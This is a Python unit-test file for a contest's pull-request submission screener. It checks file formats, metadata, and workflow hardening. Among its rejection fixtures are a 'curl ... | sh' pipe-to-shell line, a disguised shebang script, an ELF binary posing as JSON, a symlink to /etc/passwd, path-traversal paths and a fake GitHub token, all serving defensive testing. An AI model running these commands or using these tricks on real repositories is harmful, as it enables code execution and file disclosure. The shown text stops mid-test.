# Copyright 2026 Race to Zero contributors
# SPDX-License-Identifier: Apache-2.0
"""Unit tests for the pure-stdlib PR submission screener."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
import sys
import unittest

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPTS_DIR = REPO_ROOT / "scripts"
FIXTURES_DIR = Path(__file__).resolve().parent / "fixtures"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import screen_submission as screener


def _sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _make_metadata(
    *,
    race_id: str = "M03",
    spec_version: int = 1,
    submission_id: str = "sub-test-001",
    track: str = "algorithm",
    candidate_file: str = "candidate.sbean",
    candidate_bytes: bytes,
    **overrides,
) -> dict:
    meta = {
        "schema_version": "rtz-submission-metadata-v1",
        "race_id": race_id,
        "spec_version": spec_version,
        "submission_id": submission_id,
        "track": track,
        "candidate_file": candidate_file,
        "candidate_sha256": _sha256(candidate_bytes),
        "parent_id": "baseline",
        "contract_sha256": "a" * 64,
        "authorship_mode": "ai_assisted",
        "unpaid_ack": True,
        "contribution_consent": True,
    }
    meta.update(overrides)
    return meta


def _json_bytes(obj: object) -> bytes:
    return (json.dumps(obj, indent=2) + "\n").encode("utf-8")


class TestScreenSubmission(unittest.TestCase):
    def setUp(self) -> None:
        self.sbean_bytes = (FIXTURES_DIR / "valid_m03.sbean").read_bytes()
        self.plan_bytes = (FIXTURES_DIR / "valid_plan.json").read_bytes()
        self.obean_bytes = (FIXTURES_DIR / "valid_opt.obean").read_bytes()

    def test_repo_submissions_dir_has_no_fake_entries(self) -> None:
        sub_root = REPO_ROOT / "submissions"
        entries = sorted(p.name for p in sub_root.iterdir())
        self.assertIn("README.md", entries)
        allowed_files = {"candidate.sbean", "metadata.json", "notes.md"}
        for entry in entries:
            if entry == "README.md":
                continue
            self.assertTrue(
                screener.is_valid_race_dir(entry),
                f"Unexpected submissions entry: {entry}",
            )
            is_opt_race = bool(screener.RSI_ALPHA_RACE_RE.fullmatch(entry))
            race_dir = sub_root / entry
            self.assertTrue(race_dir.is_dir(), f"Expected directory for race {entry}")
            for ver_dir in sorted(race_dir.iterdir()):
                self.assertRegex(ver_dir.name, r"^v[1-9][0-9]*$", f"Bad version dir: {ver_dir}")
                self.assertTrue(ver_dir.is_dir())
                for sub_dir in sorted(ver_dir.iterdir()):
                    self.assertTrue(sub_dir.is_dir(), f"Unexpected file in {ver_dir}: {sub_dir}")
                    self.assertNotIn("fake", sub_dir.name.lower())
                    self.assertNotIn("sample", sub_dir.name.lower())
                    self.assertNotIn("dummy", sub_dir.name.lower())
                    names = {f.name for f in sub_dir.iterdir()}
                    self.assertIn("candidate.sbean", names, f"Missing candidate.sbean in {sub_dir}")
                    self.assertIn("metadata.json", names, f"Missing metadata.json in {sub_dir}")
                    self.assertTrue(names.issubset(allowed_files), f"Unexpected files in {sub_dir}: {names}")
                    for f in sub_dir.iterdir():
                        self.assertTrue(f.is_file() and not f.is_symlink(), f"Non-regular file: {f}")
                    # Strict profile separation between algorithm and RSI@home optimiser directories.
                    meta_doc = json.loads((sub_dir / "metadata.json").read_text(encoding="utf-8"))
                    sbean_txt = (sub_dir / "candidate.sbean").read_text(encoding="utf-8")
                    if is_opt_race:
                        self.assertEqual(meta_doc.get("track"), "optimiser", f"Expected optimiser track in {sub_dir}")
                        self.assertIn("#@kind opt", sbean_txt, f"Expected #@kind opt in {sub_dir}")
                    else:
                        self.assertEqual(meta_doc.get("track", "algorithm"), "algorithm", f"Unexpected optimiser track in {sub_dir}")
                        self.assertNotIn("#@kind opt", sbean_txt, f"Optimiser profile forbidden in {sub_dir}")

        # Positive & negative race-dir checks: canonical algorithm (incl. G4-01/G4-02) or OPT-01..OPT-05 IDs.
        for good in ("M03", "CL01", "AD01", "SP01", "ML179", "G4-01", "G4-02", "OPT-01", "OPT-05"):
            self.assertTrue(screener.is_valid_race_dir(good), f"Should accept {good!r}")
        for bad in ("OPT-00", "OPT-06", "OPT-99", "G4-0", "G4-999", "G5-01", "FAKE-01", "BAD", "opt-01", "../M03"):
            self.assertFalse(screener.is_valid_race_dir(bad), f"Should reject {bad!r}")

    def test_valid_sbean_submission_passes(self) -> None:
        meta = _make_metadata(candidate_bytes=self.sbean_bytes)
        files = [
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/notes.md", content_bytes=b"Short factual note.\n"),
        ]
        res = screener.screen_pr_files(files)
        self.assertTrue(res.ok, res.errors)
        d = res.to_dict()
        self.assertEqual(res.race_id, "M03")
        self.assertEqual(res.spec_version, 1)
        self.assertEqual(d["sbean_version"], 1)
        self.assertEqual(d["sbean_kind"], "bean")
        self.assertIsNone(d["case_id"])
        self.assertEqual(d["authorship_mode"], "ai_assisted")
        self.assertEqual(res.candidate_sha256, _sha256(self.sbean_bytes))

    def test_valid_sbean_v2_n03_and_o02_pass(self) -> None:
        eng_root = REPO_ROOT.parent / "race-to-zero-engine"
        if not eng_root.is_dir():
            self.skipTest("Sibling race-to-zero-engine checkout unavailable.")
        if str(eng_root) not in sys.path:
            sys.path.insert(0, str(eng_root))
        from checkers.bean import sbean as eng_sbean

        for race_id, spec_ver, case_id, sub_id, text in (
            ("N03", 2, "N03-1", "sub-n03-v2-001", eng_sbean.SAMPLE_SBEAN_N03_V2),
            ("O02", 1, "O02-1", "sub-o02-v1-001", eng_sbean.SAMPLE_SBEAN_O02_V1),
        ):
            raw = text.encode("utf-8")
            meta = _make_metadata(
                race_id=race_id,
                spec_version=spec_ver,
                submission_id=sub_id,
                case_id=case_id,
                candidate_file="candidate.sbean",
                candidate_bytes=raw,
            )
            prefix = f"submissions/{race_id}/v{spec_ver}/{sub_id}"
            res = screener.screen_pr_files([
                screener.PRFileEntry(f"{prefix}/candidate.sbean", content_bytes=raw),
                screener.PRFileEntry(f"{prefix}/metadata.json", content_bytes=_json_bytes(meta)),
            ])
            self.assertTrue(res.ok, res.errors)
            d = res.to_dict()
            self.assertEqual(d["sbean_version"], 2)
            self.assertEqual(d["sbean_kind"], "alg")
            self.assertEqual(d["case_id"], case_id)
            self.assertEqual(d["authorship_mode"], "ai_assisted")

    def test_rejects_legacy_plan_json_obean_and_raw_formats(self) -> None:
        # 1. Legacy plan.json rejected
        meta_plan = _make_metadata(
            race_id="N03",
            spec_version=2,
            submission_id="sub-n03-002",
            candidate_file="plan.json",
            candidate_bytes=self.plan_bytes,
        )
        res_plan = screener.screen_pr_files([
            screener.PRFileEntry("submissions/N03/v2/sub-n03-002/plan.json", content_bytes=self.plan_bytes),
            screener.PRFileEntry("submissions/N03/v2/sub-n03-002/metadata.json", content_bytes=_json_bytes(meta_plan)),
        ])
        self.assertFalse(res_plan.ok)

        # 2. .obean rejected even in OPT-* track
        meta_opt = _make_metadata(
            race_id="OPT-SEARCH",
            spec_version=1,
            submission_id="opt-sub-001",
            track="optimiser",
            candidate_file="candidate.obean",
            candidate_bytes=self.obean_bytes,
        )
        res_opt = screener.screen_pr_files([
            screener.PRFileEntry("submissions/OPT-SEARCH/v1/opt-sub-001/candidate.obean", content_bytes=self.obean_bytes),
            screener.PRFileEntry("submissions/OPT-SEARCH/v1/opt-sub-001/metadata.json", content_bytes=_json_bytes(meta_opt)),
        ])
        self.assertFalse(res_opt.ok)

        # 3. Raw .bean, .cbean, .gbean, .lean, .py, .cu rejected
        for fname in ("candidate.bean", "candidate.cbean", "candidate.gbean", "proof.lean", "run.py", "kernel.cu"):
            raw = b"dummy content\n"
            m = _make_metadata(candidate_file=fname, candidate_bytes=raw)
            res = screener.screen_pr_files([
                screener.PRFileEntry(f"submissions/M03/v1/sub-test-001/{fname}", content_bytes=raw),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(m)),
            ])
            self.assertFalse(res.ok, f"Expected rejection for {fname}")

        # 4. Disguised JSON, BOM, missing/duplicate/malformed headers, #@case on v1, case mismatch, forbidden tokens
        bad_payloads = [
            ("json-as-sbean", b'#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\n{"order":[0]}\n'),
            ("utf8-bom", b"\xef\xbb\xbf" + self.sbean_bytes),
            ("missing-kind", b"#@sbean version=2\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\nalg a {}\n"),
            ("dup-kind", b"#@sbean version=2\n#@kind alg\n#@kind bean\n#@race N03\n#@spec_version 2\n#@parent baseline\nalg a {}\n"),
            ("bad-kind-v1", b"#@sbean version=1\n#@kind alg\n#@race N03\n#@spec_version 2\n#@parent baseline\nalg a {}\n"),
            ("dup-case", b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@case N03-2\n#@parent baseline\nalg a {}\n"),
            ("malformed-case", b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case ../bad\n#@parent baseline\nalg a {}\n"),
            ("case-on-v1", b"#@sbean version=1\n#@kind bean\n#@race M03\n#@spec_version 1\n#@case M03-1\n#@parent none\nbean b() -> () {}\n"),
            ("tok-oracle", b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\nalg a { oracle x; }\n"),
            ("tok-assume", b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\nalg a { assume true; }\n"),
            ("tok-include", b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\n#include <stdio.h>\n"),
        ]
        for label, payload in bad_payloads:
            m = _make_metadata(candidate_bytes=payload)
            res = screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=payload),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(m)),
            ])
            self.assertFalse(res.ok, f"Expected rejection for {label}")

        # 5. metadata.json case_id mismatch vs #@case rejected
        v2_raw = (
            b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n"
            b"#@case N03-1\n#@parent baseline\nalg n03_a {\n"
            b"  perm row_order[2] = [1, 0];\n"
            b"  schedule s(rows: 2) { visit row_order; restore identity; }\n}\n"
        )
        m_mismatch = _make_metadata(
            race_id="N03",
            spec_version=2,
            submission_id="sub-n03-mismatch",
            case_id="N03-2",
            candidate_bytes=v2_raw,
        )
        res_mismatch = screener.screen_pr_files([
            screener.PRFileEntry("submissions/N03/v2/sub-n03-mismatch/candidate.sbean", content_bytes=v2_raw),
            screener.PRFileEntry("submissions/N03/v2/sub-n03-mismatch/metadata.json", content_bytes=_json_bytes(m_mismatch)),
        ])
        self.assertFalse(res_mismatch.ok)
        self.assertTrue(any("case_id" in e for e in res_mismatch.errors), res_mismatch.errors)

    def test_rejects_executable_scripts_binaries_and_modes(self) -> None:
        meta = _make_metadata(candidate_bytes=self.sbean_bytes)
        # Executable extension
        res_py = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/run.py", content_bytes=b"print(1)\n"),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
        ])
        self.assertFalse(res_py.ok)

        # Executable mode 100755
        res_exec = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", mode="100755", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
        ])
        self.assertFalse(res_exec.ok)

        # ELF binary disguised as plan.json
        elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 16
        meta_elf = _make_metadata(candidate_file="plan.json", candidate_bytes=elf)
        res_elf = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/plan.json", content_bytes=elf),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta_elf)),
        ])
        self.assertFalse(res_elf.ok)

        # Shebang disguised as candidate.sbean
        shebang = b"#!/bin/sh\necho hi\n"
        meta_sh = _make_metadata(candidate_bytes=shebang)
        res_sh = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=shebang),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta_sh)),
        ])
        self.assertFalse(res_sh.ok)

    def test_rejects_symlinks_submodules_and_control_paths(self) -> None:
        meta = _make_metadata(candidate_bytes=self.sbean_bytes)
        res_sym = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", mode="120000", file_type="symlink", content_bytes=b"/etc/passwd"),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
        ])
        self.assertFalse(res_sym.ok)

        res_submod = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", mode="160000", file_type="submodule", content_bytes=b"deadbeef"),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
        ])
        self.assertFalse(res_submod.ok)

        for bad_path in (
            ".github/workflows/ci.yml",
            "assets/mark.svg",
            "assets/evil.svg",
            "scripts/screen_submission.py",
            "schemas/submission-metadata.schema.json",
            "CODEOWNERS",
            "submissions/README.md",
            "submissions/M03/../scripts/evil.py",
            "random/path/plan.json",
        ):
            res = screener.screen_pr_files([
                screener.PRFileEntry(bad_path, content_bytes=b"tamper"),
            ])
            self.assertFalse(res.ok, f"Expected rejection for {bad_path}")

    def test_rejects_modifying_existing_records_and_multiple_dirs(self) -> None:
        meta = _make_metadata(candidate_bytes=self.sbean_bytes)
        res_mod = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", status="modified", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
        ])
        self.assertFalse(res_mod.ok)

        res_exist = screener.screen_pr_files(
            [
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta)),
            ],
            existing_accepted_dirs=frozenset({"submissions/M03/v1/sub-test-001"}),
        )
        self.assertFalse(res_exist.ok)

        res_multi = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-a/candidate.sbean", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-b/candidate.sbean", content_bytes=self.sbean_bytes),
        ])
        self.assertFalse(res_multi.ok)

    def test_rejects_oversized_duplicate_keys_and_self_declared_fields(self) -> None:
        big = b"#" + b"a" * (screener.FILE_BYTE_LIMITS["candidate.sbean"] + 1)
        meta_big = _make_metadata(candidate_bytes=big)
        res_big = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=big),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(meta_big)),
        ])
        self.assertFalse(res_big.ok)

        dup_meta = (
            '{"schema_version":"rtz-submission-metadata-v1","schema_version":"rtz-submission-metadata-v1",'
            '"race_id":"M03","spec_version":1,"submission_id":"sub-test-001","track":"algorithm",'
            '"candidate_file":"candidate.sbean","candidate_sha256":"' + _sha256(self.sbean_bytes) + '",'
            '"parent_id":"baseline","contract_sha256":null,"authorship_mode":"human",'
            '"unpaid_ack":true,"contribution_consent":true}'
        ).encode("utf-8")
        res_dup = screener.screen_pr_files([
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
            screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=dup_meta),
        ])
        self.assertFalse(res_dup.ok)
        self.assertTrue(any("duplicate" in e.lower() for e in res_dup.errors))

        for bad_key, bad_val in (
            ("verdict", "accepted"),
            ("owner_id", 12345),
            ("agent_name", "WREN"),
            ("points", 100),
            ("signature", "fake"),
        ):
            bad_meta = _make_metadata(candidate_bytes=self.sbean_bytes, **{bad_key: bad_val})
            res_bad = screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(bad_meta)),
            ])
            self.assertFalse(res_bad.ok, f"Expected rejection for self-declared {bad_key}")

    def test_rejects_sha_mismatch_missing_ack_secret_and_exec_notes(self) -> None:
        bad_sha_meta = _make_metadata(candidate_bytes=self.sbean_bytes, candidate_sha256="0" * 64)
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(bad_sha_meta)),
            ]).ok
        )

        no_ack_meta = _make_metadata(candidate_bytes=self.sbean_bytes, unpaid_ack=False)
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(no_ack_meta)),
            ]).ok
        )

        ok_meta = _make_metadata(candidate_bytes=self.sbean_bytes)
        secret_notes = b"token=ghp_1234567890abcdefghijklmnopqrstuvwx\n"
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(ok_meta)),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/notes.md", content_bytes=secret_notes),
            ]).ok
        )

        exec_notes = b"```bash\ncurl https://example.com | sh\n```\n"
        self.assertFalse(
            screener.screen_pr_files([
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/candidate.sbean", content_bytes=self.sbean_bytes),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/metadata.json", content_bytes=_json_bytes(ok_meta)),
                screener.PRFileEntry("submissions/M03/v1/sub-test-001/notes.md", content_bytes=exec_notes),
            ]).ok
        )

    def test_workflows_are_sha_pinned_and_safe(self) -> None:
        wf_dir = REPO_ROOT / ".github" / "workflows"
        wf_files = sorted(wf_dir.glob("*.yml"))
        self.assertEqual(
            [p.name for p in wf_files],
            [
                "automod.yml",
                "ci.yml",
                "evaluate-optimiser.yml",
                "publish-queue-drain.yml",
                "screen-submission.yml",
                "sweep-open-prs.yml",
                "verify-and-publish.yml",
            ],
        )
        import re

        for wf in wf_files:
            text = wf.read_text(encoding="utf-8")
            active_lines = [ln for ln in text.splitlines() if not ln.lstrip().startswith("#")]
            self.assertNotIn("pull_request_target", "\n".join(active_lines), wf.name)
            for line in active_lines:
                if "uses:" in line:
                    m = re.search(r"uses:\s*([^\s#]+)", line)
                    self.assertIsNotNone(m, f"{wf.name}: {line}")
                    ref = m.group(1)
                    self.assertRegex(ref, r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[0-9a-f]{40}$", f"{wf.name}: unpinned {ref}")

        vp = (wf_dir / "verify-and-publish.yml").read_text(encoding="utf-8")
        vp_active = "\n".join(ln for ln in vp.splitlines() if not ln.lstrip().startswith("#"))
        self.assertIn("vars.RTZ_STAGE_1_2_ENABLED == 'true'", vp_active)
        self.assertIn("hybrid-ed25519-ml-dsa-65", vp_active)
        self.assertIn("RTZ_VERIFIER_ED25519_PRIVATE_KEY_PEM", vp_active)
        self.assertIn("RTZ_VERIFIER_ML_DSA_65_PRIVATE_KEY_PEM", vp_active)
        # Ensure secrets live ONLY in publish-verified-result (Job 2), never in verify-submission (Job 1).
        job1, job2 = vp_active.split("publish-verified-result:", 1)
        self.assertNotIn("RTZ_VERIFIER_ED25519_PRIVATE_KEY_PEM", job1)
        self.assertNotIn("RTZ_VERIFIER_ML_DSA_65_PRIVATE_KEY_PEM", job1)
        self.assertNotIn("RTZ_DATA_LANE_DISPATCH_TOKEN", job1)
        self.assertNotIn("RTZ_PUBLISHER_APP_PRIVATE_KEY", job1)
        self.assertIn("RTZ_VERIFIER_ED25519_PRIVATE_KEY_PEM", job2)
        self.assertIn("issues: write", job2)
        # Job 2 must NOT serialize behind a lossy global concurrency group; it uses per-PR signing/enqueuing.
        self.assertNotIn("publish-merge-gate-main", job2)
        self.assertIn("publish-sign-enqueue-", job2)
        self.assertIn("cancel-in-progress: false", job2)
        self.assertIn("publish_queue.py enqueue", job2)
        self.assertIn("publish-queue-state", job2)
        self.assertIn("competition-data", job1)
        self.assertIn("competition-data", job2)
        self.assertIn("actions/create-github-app-token@acaece7d8da19e4b5d04e168913c70a76932682e", job2)
        # Serial single-consumer drainer workflow checks.
        drain_wf = (wf_dir / "publish-queue-drain.yml").read_text(encoding="utf-8")
        drain_active = "\n".join(ln for ln in drain_wf.splitlines() if not ln.lstrip().startswith("#"))
        self.assertIn("group: publish-queue-drain", drain_active)
        self.assertIn("cancel-in-progress: false", drain_active)
        self.assertIn("1515721584", drain_active)
        self.assertIn("1515109377", drain_active)
        self.assertIn("publish_queue.py drain", drain_active)
        self.assertNotIn("pull_request_target", drain_active)
        self.assertNotIn("issue_comment", drain_active)
        self.assertNotIn("discussion_comment", drain_active)
        self.assertNotIn("--admin", drain_active)
        # H-08: workflow_run must NOT filter by branches (filters head_branch, breaking PRs).
        wr_section = vp_active.split("workflow_dispatch:", 1)[0]
        self.assertIn("workflow_run:", wr_section)
        self.assertNotIn("branches:", wr_section)
        # H-08: Job 2 passes explicit pre-signing binding expectations into sign-receipt.
        for flag in ("--expected-pr-number", "--expected-head-sha", "--expected-verifier-sha"):
            self.assertIn(flag, job2)
        # Verify publish gate enforces 7 dispatch inputs (incl. merge_commit_sha), merge-before-dispatch,
        # zero --admin bypass, sanitization, closing-keyword guard, and non-zero exits on failure.
        gate_src = (REPO_ROOT / "scripts" / "pr_publish_gate.py").read_text(encoding="utf-8")
        for key in ("pr_number", "pr_head_sha", "merge_commit_sha", "submission_id", "race_id", "spec_version", "receipt_json_b64"):
            self.assertIn(f'"{key}"', gate_src)
        self.assertNotIn('"signed_receipt_b64"', gate_src)
        self.assertNotIn('"--admin"', gate_src)
        self.assertNotIn("'--admin'", gate_src)
        self.assertIn("sanitize_comment_text", gate_src)
        self.assertIn("source_kind", gate_src)
        self.assertIn("canonical_sbean_sha256", gate_src)
        self.assertIn("lowered_ir_sha256", gate_src)
        self.assertIn("rejection_category", gate_src)
        self.assertIn("search_space_status", gate_src)
        self.assertIn("Research thread: #{issue_num}", gate_src)
        self.assertIn("_CLOSING_KEYWORD_RE", gate_src)
        self.assertLess(gate_src.index('"gh", "pr", "merge"'), gate_src.index("_DATA_LANE_WORKFLOW_URL,"))
        # OpenSSL 3.5.10 cached source build (zero $CONDA dependency, SHA-256 verified).
        self.assertNotIn("$CONDA", vp_active)
        self.assertIn("809c73022dfbda5dc7c6c6908cb838d59cbbace61c02f4e6b5cbf0b3c456ca03", job2)
        self.assertIn("./config --prefix=/opt/rtz-openssl", job2)
        self.assertNotIn("./Configure", job2)
        self.assertIn("actions/cache@5a3ec84eff668545956fd18022155c47e93e2684", job2)
        # Immutable repo ID trust guards (1515721584 / 1515109377).
        self.assertIn("repository: race-to-zero/race-to-zero-engine", job1)
        self.assertIn("repository: race-to-zero/race-to-zero-engine", job2)
        self.assertNotIn("repository: race-to-zero/open-algorithm-agents", vp_active)
        self.assertIn("1515721584", job1)
        self.assertIn("1515109377", job1)
        self.assertIn("1515721584", job2)
        self.assertIn("1515109377", job2)
        screen = (wf_dir / "screen-submission.yml").read_text(encoding="utf-8")
        self.assertIn("github.event.pull_request.base.sha", screen)
        # H-06 regression: ci.yml must never run on pull_request (no untrusted PR checkout/test exec).
        ci_active = "\n".join(
            ln for ln in (wf_dir / "ci.yml").read_text(encoding="utf-8").splitlines()
            if not ln.lstrip().startswith("#")
        )
        self.assertNotIn("pull_request:", ci_active)

    def test_run_pr_verification_closed_invalid_and_hybrid_receipt(self) -> None:
        import os
        import tempfile
        import run_pr_verification as rpv

        eng_root = REPO_ROOT.parent / "race-to-zero-engine"
        if not eng_root.is_dir():
            self.skipTest("Sibling race-to-zero-engine checkout unavailable.")

        with tempfile.TemporaryDirectory(prefix="rtz_rpv_") as td:
            td_path = Path(td)
            # 1. Fail closed when race is not open (e.g. M03 gm-held draft).
            bad_sbean = (
                b"#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n"
                b"#@case N03-1\n#@parent baseline\nalg n03_bad {\n"
                b"  perm row_order[16] = [0, 0, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15];\n"
                b"  schedule s(rows: 16) { visit row_order; restore identity; }\n}\n"
            )
            cand_dir = td_path / "cand"
            cand_dir.mkdir()
            (cand_dir / "candidate.sbean").write_bytes(bad_sbean)
            (cand_dir / "metadata.json").write_bytes(_json_bytes({
                "schema_version": "rtz-submission-metadata-v1",
                "race_id": "N03",
                "spec_version": 2,
                "case_id": "N03-1",
                "submission_id": "sub-n03-bad",
                "track": "algorithm",
                "candidate_file": "candidate.sbean",
                "candidate_sha256": _sha256(bad_sbean),
                "parent_id": "baseline",
                "contract_sha256": None,
                "authorship_mode": "ai_assisted",
                "unpaid_ack": True,
                "contribution_consent": True,
            }))
            closed_report = {
                "ok": True,
                "race_id": "M03",
                "spec_version": 1,
                "submission_id": "sub-m03",
                "submission_dir": "submissions/M03/v1/sub-m03",
                "candidate_file": "candidate.sbean",
                "candidate_sha256": _sha256(bad_sbean),
            }
            res_closed = rpv.run_verify(
                verifier_root=eng_root,
                screen_report=closed_report,
                candidate_dir=cand_dir,
                pr_number=7,
                pr_head_sha="a" * 40,
                verifier_commit_sha="b" * 40,
                replay_lean=False,
            )
            self.assertFalse(res_closed["accepted"])
            self.assertFalse(res_closed["strict_improvement"])

            # 2. Synthetic open-snapshot verifier root proves invalid .sbean fails closed with categories.
            fake_root = td_path / "ver_root"
            (fake_root / "snapshots" / "public").mkdir(parents=True)
            (fake_root / "snapshots" / "public" / "snapshot.json").write_text(
                json.dumps({
                    "intake_paused": False,
                    "open_races": [
                        {"id": "N03", "spec_version": 2, "status": "open"},
                        {"id": "O02", "spec_version": 1, "status": "open"},
                    ],
                    "entries": [],
                }),
                encoding="utf-8",
            )
            # Link checkers/ and challenges/ read-only so isolated subprocess can import them.
            (fake_root / "checkers").symlink_to(eng_root / "checkers")
            (fake_root / "challenges").symlink_to(eng_root / "challenges")
            (fake_root / "transparency").symlink_to(eng_root / "transparency")
            (fake_root / "security").symlink_to(eng_root / "security")

            def _verify_payload(race_id: str, spec_ver: int, cand_file: str, raw: bytes, case_id: str | None = None, pr_num: int = 8) -> dict:
                d = td_path / f"cand_{pr_num}"
                d.mkdir(exist_ok=True)
                (d / cand_file).write_bytes(raw)
                meta = {
                    "schema_version": "rtz-submission-metadata-v1",
                    "race_id": race_id,
                    "spec_version": spec_ver,
                    "submission_id": f"sub-{race_id.lower()}-{pr_num}",
                    "track": "algorithm",
                    "candidate_file": cand_file,
                    "candidate_sha256": _sha256(raw),
                    "parent_id": "baseline",
                    "contract_sha256": None,
                    "authorship_mode": "ai_assisted",
                    "unpaid_ack": True,
                    "contribution_consent": True,
                }
                if case_id is not None:
                    meta["case_id"] = case_id
                (d / "metadata.json").write_bytes(_json_bytes(meta))
                rep = {
                    "ok": True,
                    "race_id": race_id,
                    "spec_version": spec_ver,
                    "case_id": case_id,
                    "submission_id": f"sub-{race_id.lower()}-{pr_num}",
                    "submission_dir": f"submissions/{race_id}/v{spec_ver}/sub-{race_id.lower()}-{pr_num}",
                    "authorship_mode": "ai_assisted",
                    "candidate_file": cand_file,
                    "candidate_sha256": _sha256(raw),
                }
                return rpv.run_verify(
                    verifier_root=fake_root,
                    screen_report=rep,
                    candidate_dir=d,
                    pr_number=pr_num,
                    pr_head_sha="a" * 40,
                    verifier_commit_sha="b" * 40,
                    replay_lean=False,
                )

            # 2a. Non-bijective N03 perm (duplicate index) -> invalid_syntax with line:col.
            res_bad = _verify_payload("N03", 2, "candidate.sbean", bad_sbean, case_id="N03-1", pr_num=8)
            self.assertFalse(res_bad["accepted"])
            self.assertFalse(res_bad["strict_improvement"])
            self.assertEqual(res_bad["source_kind"], "sbean")
            self.assertEqual(res_bad["verifier_repo_id"], 1515109377)
            self.assertEqual(res_bad["rejection_category"], "invalid_syntax")
            self.assertIn("line ", res_bad["reason"])

            # 2b. plan.json rejected by run_verify too.
            res_plan = _verify_payload("N03", 2, "plan.json", self.plan_bytes, case_id="N03-1", pr_num=9)
            self.assertFalse(res_plan["accepted"])
            self.assertEqual(res_plan["rejection_category"], "invalid_syntax")

            # 2c. JSON disguised as .sbean -> invalid_syntax.
            json_as_sbean = b'#@sbean version=2\n#@kind alg\n#@race N03\n#@spec_version 2\n#@case N03-1\n#@parent baseline\n{"order":[0]}\n'
            res_json = _verify_payload("N03", 2, "candidate.sbean", json_as_sbean, case_id="N03-1", pr_num=10)
            self.assertFalse(res_json["accepted"])
            self.assertEqual(res_json["rejection_category"], "invalid_syntax")

            # 2d. Wrong restore in N03 -> mathematically_incorrect.
